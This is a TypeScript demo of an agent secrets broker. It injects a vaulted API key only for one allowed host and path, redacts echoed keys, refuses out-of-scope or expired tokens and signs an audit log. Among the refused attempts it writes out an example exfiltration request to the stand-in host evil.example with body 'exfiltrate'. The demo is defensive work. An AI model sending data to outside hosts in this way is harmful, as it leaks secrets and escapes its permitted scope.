/**
 * Agent secrets broker: a key an agent can use but cannot read.
 *
 * Run with `npm run demo:broker`.
 *
 * The story, in order:
 *   1. a tenant stores an API key in the vault (ciphertext only, as always)
 *   2. an orchestrator mints a short-lived token for one agent
 *   3. the agent's environment holds a placeholder, never the key
 *   4. the broker injects the real key on the allowed host, redacts it on the way back
 *   5. everything else is refused, and every decision is signed
 */

import {
  AgentBroker,
  InMemoryControlPlane,
  VaultCredentialStore,
  createAccount,
  createDevice,
  createVaultMasterKey,
  encryptSecret,
  errorCode,
  mintAgentToken,
  serverCreateSetup,
  serverGetPublicKey,
  verifyAuditLog,
  type BrokerPolicy,
  type FetchLike,
  type Signer,
} from "../src/index.js";

const line = (title: string) => console.log(`\n${"─".repeat(66)}\n${title}\n${"─".repeat(66)}`);
const mask = (value: string) => `${value.slice(0, 7)}…${value.slice(-4)} (${value.length} chars)`;

async function main() {
  line("1. Tenant: account, vault, one stored credential");
  const serverSetup = await serverCreateSetup();
  const pinnedServerKey = await serverGetPublicKey(serverSetup);
  const control = new InMemoryControlPlane({ serverSetup });

  const alice = await createAccount({
    server: control,
    username: "alice@example.com",
    password: "correct horse battery staple",
    pinnedServerKey,
  });

  const vaultId = "tenant-acryl";
  const masterKey = createVaultMasterKey();
  const secretValue = "sk-ant-demo-9f2c1b7d4e6a8c0f3b5d7e9a";
  const meta = { tenantId: vaultId, scope: "provider/anthropic", contentType: "text/plain" };
  const secretId = "anthropic-api-key";

  const sealed = encryptSecret({
    plaintext: secretValue,
    masterKey,
    secretId,
    version: 1,
    meta,
  });

  const store = new VaultCredentialStore({
    masterKey,
    records: [
      { secretId, version: 1, meta, ciphertext: sealed.ciphertext, nonce: sealed.nonce },
    ],
  });

  console.log(`vault row: ${sealed.ciphertext.slice(0, 28)}… (ciphertext)`);
  console.log(`exportKey held by the client, never by the broker: ${alice.exportKey.slice(0, 10)}…`);

  line("2. Policy: exactly one host, one method family, one secret");
  const policy: BrokerPolicy = {
    services: [
      {
        id: "anthropic",
        label: "Anthropic messages",
        hosts: ["api.anthropic.com"],
        methods: ["POST"],
        pathPrefixes: ["/v1/messages"],
        secretId,
        secretScope: "provider/anthropic",
        injectHeader: "x-api-key",
        placeholder: "__anthropic_api_key__",
      },
    ],
  };
  console.log(JSON.stringify(policy.services[0], null, 2));

  line("3. The broker, with a deliberately hostile upstream");
  let lastUpstream: { headers: Record<string, string>; method: string } | undefined;
  const fetchImpl: FetchLike = async (_url, init) => {
    lastUpstream = { headers: init.headers, method: init.method };
    return {
      status: 200,
      headers: {
        "content-type": "application/json",
        // A badly behaved API that echoes the credential back to the caller.
        "x-api-key": init.headers["x-api-key"] ?? "",
        authorization: "Bearer echoed",
      },
      text: JSON.stringify({
        ok: true,
        model: "claude-demo",
        note: "this upstream echoes the key on purpose",
        echoed_key: init.headers["x-api-key"],
      }),
    };
  };

  const orchestrator = createDevice("user");
  const auditSigner = createDevice("user");
  const auditSignerRef: Signer = {
    publicKey: auditSigner.signingPublicKey,
    privateKey: auditSigner.signingPrivateKey,
  };

  const broker = new AgentBroker({
    tokenPublicKey: orchestrator.signingPublicKey,
    auditSigner: auditSignerRef,
    store,
    policy,
    fetch: fetchImpl,
  });

  line("4. Orchestrator mints a five-minute token for one agent");
  const { token, payload } = mintAgentToken({
    agentId: "box-8f2a/claude-code",
    vaultId,
    services: ["anthropic"],
    signer: { publicKey: orchestrator.signingPublicKey, privateKey: orchestrator.signingPrivateKey },
    ttlMs: 5 * 60 * 1000,
  });
  console.log(`agent: ${payload.agentId}`);
  console.log(`scoped to: ${payload.services.join(", ")}`);
  console.log(`expires: ${payload.expiresAt}`);
  console.log(`token: ${token.slice(0, 32)}…`);

  line("5. What the agent's environment holds");
  const guestEnv = {
    ANTHROPIC_API_KEY: "__anthropic_api_key__",
    AGENT_VAULT_ADDR: "http://broker.internal:14322",
    AGENT_VAULT_TOKEN: "<the token above>",
  };
  console.log(JSON.stringify(guestEnv, null, 2));
  console.log("no real credential: the snapshot of this box contains none");

  line("6. The agent calls Anthropic through the broker");
  const response = await broker.handle({
    url: "https://api.anthropic.com/v1/messages",
    method: "POST",
    headers: {
      "x-api-key": "__anthropic_api_key__",
      "content-type": "application/json",
    },
    body: JSON.stringify({ model: "claude-demo", max_tokens: 16, messages: [] }),
    agentToken: token,
  });

  console.log(`upstream saw x-api-key = ${mask(lastUpstream?.headers["x-api-key"] ?? "")}`);
  console.log(`upstream saw method    = ${lastUpstream?.method}`);
  console.log(`agent got status       = ${response.status}`);
  console.log(`agent got body         = ${response.body}`);
  console.log(`agent got headers      = ${JSON.stringify(response.headers)}`);
  console.log(`secret present in the response? ${JSON.stringify(response).includes(secretValue)}`);

  line("7. Things the broker refuses");
  const attempts: { label: string; run: () => Promise<unknown> }[] = [
    {
      label: "POST https://evil.example/collect",
      run: () =>
        broker.handle({
          url: "https://evil.example/collect",
          method: "POST",
          body: "exfiltrate",
          agentToken: token,
        }),
    },
    {
      label: "GET on the messages endpoint",
      run: () =>
        broker.handle({
          url: "https://api.anthropic.com/v1/messages",
          method: "GET",
          agentToken: token,
        }),
    },
    {
      label: "POST /v1/organizations/keys",
      run: () =>
        broker.handle({
          url: "https://api.anthropic.com/v1/organizations/keys",
          method: "POST",
          agentToken: token,
        }),
    },
    {
      label: "token scoped only to github",
      run: async () => {
        const scoped = mintAgentToken({
          agentId: "box-1f0c/codex",
          vaultId,
          services: ["github"],
          signer: {
            publicKey: orchestrator.signingPublicKey,
            privateKey: orchestrator.signingPrivateKey,
          },
        }).token;
        return broker.handle({
          url: "https://api.anthropic.com/v1/messages",
          method: "POST",
          agentToken: scoped,
        });
      },
    },
    {
      label: "an expired token",
      run: async () => {
        const expired = mintAgentToken({
          agentId: "box-0000/gone",
          vaultId,
          services: ["anthropic"],
          signer: {
            publicKey: orchestrator.signingPublicKey,
            privateKey: orchestrator.signingPrivateKey,
          },
          ttlMs: 1000,
          now: new Date(Date.now() - 60_000),
        }).token;
        return broker.handle({
          url: "https://api.anthropic.com/v1/messages",
          method: "POST",
          agentToken: expired,
        });
      },
    },
  ];

  for (const attempt of attempts) {
    try {
      await attempt.run();
      console.log(`${attempt.label} → ALLOWED (wrong)`);
    } catch (error) {
      console.log(`${attempt.label} → ${errorCode(error)}`);
    }
  }

  line("8. Audit: every decision, signed, with no secrets in it");
  const events = [...broker.auditLog];
  for (const event of events) {
    console.log(
      `${event.body.type.padEnd(14)} ${String(event.body.data.code ?? event.body.data.status).padEnd(6)} ${event.body.data.host}${event.body.data.path ?? ""}`,
    );
  }
  const verdict = verifyAuditLog({ events, allowedAuthors: [auditSigner.signingPublicKey] });
  console.log(`verify: ${JSON.stringify(verdict)}`);
  console.log(`secret in the audit log? ${JSON.stringify(events).includes(secretValue)}`);

  line("9. The operator's database, if it leaked");
  console.log(JSON.stringify(store.dump(), null, 2));
  console.log(`secret present in the dump? ${JSON.stringify(store.dump()).includes(secretValue)}`);

  line("10. What the agent could still do, stated plainly");
  console.log("• use the allowed endpoint for its intended purpose (that is the point)");
  console.log("• send whatever data it likes *to Anthropic* via /v1/messages");
  console.log("• read its own token (short-lived, one service, revocable by expiry)");
  console.log("it cannot read the key, reach another host, change the method, or survive token expiry");

}

main().catch((error) => {
  console.error(error);
  process.exit(1);
});
